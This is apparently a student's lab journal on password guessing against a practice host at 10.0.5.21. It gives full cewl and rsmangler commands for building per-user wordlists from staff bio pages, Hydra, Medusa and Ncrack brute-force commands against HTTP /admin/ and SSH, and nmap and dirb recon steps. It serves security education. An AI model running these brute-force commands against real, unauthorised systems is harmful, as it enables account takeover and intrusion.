### Password Guessing & Cracking – Lab Journal

## CEWL – Custom Wordlists

**Purpose**

- **CEWL** crawls a targeted website and extracts words to build **context-specific wordlists** for password guessing.

**Commands Used**

Per-user bios pages:

```bash
cewl -d 1 --with-numbers -m 5 -w frodo.txt   http://10.0.5.21/bios/frodo/
cewl -d 1 --with-numbers -m 5 -w bilbo.txt   http://10.0.5.21/bios/bilbo/
cewl -d 1 --with-numbers -m 5 -w pippin.txt  http://10.0.5.21/bios/pippin/
cewl -d 1 --with-numbers -m 5 -w samwise.txt http://10.0.5.21/bios/samwise/
```

**Post-Processing**

Check the number of words you have:

```bash
wc -l *_trimmed.txt
```

---

## rsmangler – Mangling Wordlists

**Purpose**

- **rsmangler** takes a small set of meaningful words (names, places, etc.) and generates **obfuscated password candidates** (leet variants, added digits/years, capitalization changes, and so on).

**Commands Used**

```bash
rsmangler -f frodo_source.txt -m 9 -x 12 > frodo_mangled.txt
rsmangler -f bilbo_source.txt -m 9 -x 12 > bilbo_mangled.txt
rsmangler -f pippin_source.txt -m 9 -x 12 > pippin_mangled.txt
rsmangler -f samwise_source.txt -m 9 -x 12 > samwise_mangled.txt

wc -l *_mangled.txt
```

**Key Options**

- **`-m 9`**: minimum output length of 9 characters.
- **`-x 12`**: maximum output length of 12 characters.


---

## Issues Encountered & Resolutions

- **CEWL lists looked identical across users**
  - **Cause**: Using larger crawl depths(-d 2) caused CEWL to follow links and pull **all bios into each list**.
  - **Fix**: Switched to `-d 1` and targeted each **specific bio URL**, then filtered and trimmed again.

- **HTTP password false positive risk**
  - **Note**: The target required the **trailing slash** on the protected directory.
  - **Fix**: Always used `/admin/` in Hydra, not `/admin`.

- **Verifying tool results**
  - After Hydra found candidate passwords, I confirmed them **manually in a browser or via SSH** to ensure they were real and not tool artifacts.

---

## Password Guessing Tools

### Hydra

**Use Cases in This Lab**

- HTTP Basic/Digest authentication against `/admin/`.
- SSH login attempts on `10.0.5.21`.

**HTTP Example**

```bash
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /admin/
```

- **`-l`**: single username.
- **`-P`**: password list.
- **`http-get /admin/`**: HTTP module and path; the trailing `/` is important on this target.

**SSH Examples**

```bash
hydra -l frodo.baggins  -P frodo_mangled.txt   10.0.5.21 ssh
hydra -l bilbo.baggins  -P bilbo_mangled.txt   10.0.5.21 ssh
hydra -l samwise.gamgee -P samwise_mangled.txt 10.0.5.21 ssh
```

- **`ssh`**: module for SSH on port 22 (default).
- Successful attempts show a line similar to:

```text
login: <username>  password: <password>
```

**Combined Lists**

When per-user lists were not enough, I combined them:

```bash
cat frodo_mangled.txt bilbo_mangled.txt pippin_mangled.txt samwise_mangled.txt | sort -u > all_mangled.txt
hydra -l frodo -P all_mangled.txt 10.0.5.21 http-get /admin/
```

### Medusa / Ncrack (Notes)

I primarily used **Hydra** for this lab, but also noted:

- **Medusa**
  - Medusa can be used as well example below:

    ```bash
    medusa -h 10.0.5.21 -u frodo.baggins -P frodo_mangled.txt -M ssh
    ```

- **Ncrack**
  - Example SSH usage:

    ```bash
    ncrack -p 22 --user frodo.baggins -P frodo_mangled.txt 10.0.5.21
    ```

For this specific lab, **Hydra was sufficient** and was the main tool used for both HTTP and SSH.

---

## Summary of Workflow

- **Recon**
  - Used `nslookup` with the Shire DNS server to map `10.0.5.21` to its hostname.
  - Scanned with `nmap -sS -sV -Pn 10.0.5.21` to find open TCP services (SSH and HTTP).
  - Enumerated hidden web paths with `dirb http://10.0.5.21/ -r` and found `/admin/`.

- **Wordlist Generation**
  - Ran **CEWL** against each staff bio to build per-user wordlists.
  - Filtered to Proper Nouns and created small per-user source lists.

- **Mangling**
  - Ran **rsmangler** with `-m 9 -x 12` to generate realistic password candidates.
  - Kept lists under ~1,500 entries for speed.

- **Password Guessing**
  - Used **Hydra http-get** against `/admin/` with per-user lists to find HTTP passwords.
  - Reused the same or similar credentials for **SSH Hydra** attacks using `first.lastname` usernames.
  - Validated every success by logging in via browser (HTTP) or `ssh` (SSH).

---

# This Wiki was formatted and revised using AI original work is labeled "Lab 5.1: Password‐Guessing(me)"
